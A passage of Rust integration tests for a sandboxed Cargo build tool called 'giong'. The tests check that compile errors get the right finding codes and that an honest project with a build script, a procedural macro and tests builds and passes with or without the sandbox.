/// looks for and does without (a terminal, its own descriptors) is no
/// finding.
#[test]
fn a_compile_error_is_not_blamed_on_the_sandbox() {
    if !sandbox_here("a_compile_error_is_not_blamed_on_the_sandbox") {
        return;
    }
    let dir = TempDir::new("mistake");
    new_package(&dir, "mistake", "");
    dir.write(
        "src/main.rs",
        "fn main() {\n    let _: u8 = DEPLOY_TOKEN;\n}\n",
    );
    dir.write("build.rs", "fn main() {\n    panic!(\"no\")\n}\n");
    let check = || {
        let out = giong(["check", "--no-clippy", "--json"])
            .dir(dir.path())
            .env("GIONG_BUILD_SANDBOX", "1")
            .env("DEPLOY_TOKEN", "hunter2")
            .timeout(Duration::from_secs(300))
            .run();
        let v = out.report("check");
        let codes = v["findings"].as_array().unwrap().iter();
        codes
            .map(|f| f["code"].as_str().unwrap().to_string())
            .collect::<Vec<_>>()
    };
    assert_eq!(check(), ["GIONG-E5002"]);
    std::fs::remove_file(dir.join("build.rs")).unwrap();
    assert_eq!(check(), ["GIONG-E5009"]);
}

/// What honest builds do goes on as before: a build script that compiles a
/// probe and writes code, a procedural macro, tests that use the network,
/// an example in the documentation; and an ordinary cargo afterwards gets on
/// with what the sandboxed build left, and the other way round.
#[test]
fn an_honest_project_builds_and_its_tests_pass() {
    if !sandbox_here("an_honest_project_builds_and_its_tests_pass") {
        return;
    }
    let dir = TempDir::new("honest");
    dir.write(
        "Cargo.toml",
        "[package]\nname = \"honest\"\nversion = \"0.1.0\"\nedition = \"2021\"\n\n\
         [dependencies]\nup = { path = \"up\" }\n\n[workspace]\nmembers = [\"up\"]\n",
    );
    let vars = "DATABASE_URL=postgres://u:p@localhost/x\nRUSTDOC=rustdoc\n";
    dir.write(".env", vars);
    dir.write("words.txt", "one two\n");
    dir.write(
        "build.rs",
        r#"use std::{env, fs, path::Path, process::Command};
fn main() {
    println!("cargo:rerun-if-changed=words.txt");
    let out = env::var("OUT_DIR").unwrap();
    let out = Path::new(&out);
    // The probe of autocfg, anyhow and libc.
    fs::write(out.join("probe.rs"), "pub fn f() -> Option<u8> { Some(1) }").unwrap();
    let mut probe = match env::var_os("RUSTC_WRAPPER") {
        Some(w) => { let mut c = Command::new(w); c.arg(env::var_os("RUSTC").unwrap()); c }
        None => Command::new(env::var_os("RUSTC").unwrap()),
    };
    let ok = probe.args(["--crate-type=lib", "--emit=metadata", "--out-dir"]).arg(out)
        .arg(out.join("probe.rs")).status().unwrap().success();
    assert!(ok);
    let n = fs::read_to_string("words.txt").unwrap().split_whitespace().count();
    fs::write(out.join("n.rs"), format!("pub const N: usize = {n};")).unwrap();
}
"#,
    );
    dir.write(
        "src/lib.rs",
        r#"//! ```
//! assert_eq!(honest::up(), "HI");
//! ```
include!(concat!(env!("OUT_DIR"), "/n.rs"));
pub fn up() -> &'static str { up::up!(hi) }
#[cfg(test)]
mod tests {
    #[test]
    fn loopback() {
        let l = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        std::net::TcpStream::connect(l.local_addr().unwrap()).unwrap();
        assert_eq!((super::N, super::up()), (WORDS, "HI"));
    }
    const WORDS: usize = 2;
}
"#,
    );
    dir.write(
        "up/Cargo.toml",
        "[package]\nname = \"up\"\nversion = \"0.1.0\"\nedition = \"2021\"\n\
         [lib]\nproc-macro = true\ndoctest = false\n",
    );
    dir.write(
        "up/src/lib.rs",
        "#[proc_macro]\npub fn up(t: proc_macro::TokenStream) -> proc_macro::TokenStream {\n\
         format!(\"{:?}\", t.to_string().to_uppercase()).parse().unwrap()\n}\n",
    );
    // Each round has another number of words, so the build script runs again.
    let library = dir.read("src/lib.rs");
    let test = |giong_at: &Path, sandbox: &str, words: usize| {
        dir.write("words.txt", &"one ".repeat(words));
        let now = format!("usize = {words}");
        dir.write("src/lib.rs", &library.replace("usize = 2", &now));
        let out = giong(["test", "--quick", "--json"])
            .program(giong_at)
            .dir(dir.path())
            .env("GIONG_BUILD_SANDBOX", sandbox)
            .timeout(Duration::from_secs(300))
            .run();
        let v = out.report("test");
        assert_eq!(v["ok"], true, "sandbox {sandbox}: {v:#}\n{}", out.stderr);
        assert_eq!(v["data"]["runs"][0]["passed"], 2, "{v:#}");
        // RUSTDOC would take the place of the program around rustdoc.
        let left_out = v.to_string().contains(".env sets RUSTDOC: left out");
        assert_eq!(left_out, sandbox == "1", "{v:#}");
    };
    // Another giong, which then goes. (Copied by a program of its own: a
    // file this process has open to write cannot be run.)
    let other = dir.join("giong");
    let copied = std::process::Command::new("cp")
        .args([Path::new(GIONG), &other])
        .status();
    assert!(copied.unwrap().success());
    test(&other, "1", 2);
    std::fs::remove_file(&other).unwrap();
    // The directory has the tag that cargo gives one it makes.
    assert!(dir.read("target/CACHEDIR.TAG").starts_with("Signature: "));
    // An ordinary build runs the build script again, through what stands
    // for it; and a sandboxed one of this giong.
    test(GIONG.as_ref(), "0", 3);
    test(GIONG.as_ref(), "1", 4);
    // Compiled by an ordinary build, run in the sandbox.
    dir.write("build.rs", &format!("{}\n", dir.read("build.rs")));
    test(GIONG.as_ref(), "0", 5);
    test(GIONG.as_ref(), "1", 6);
}
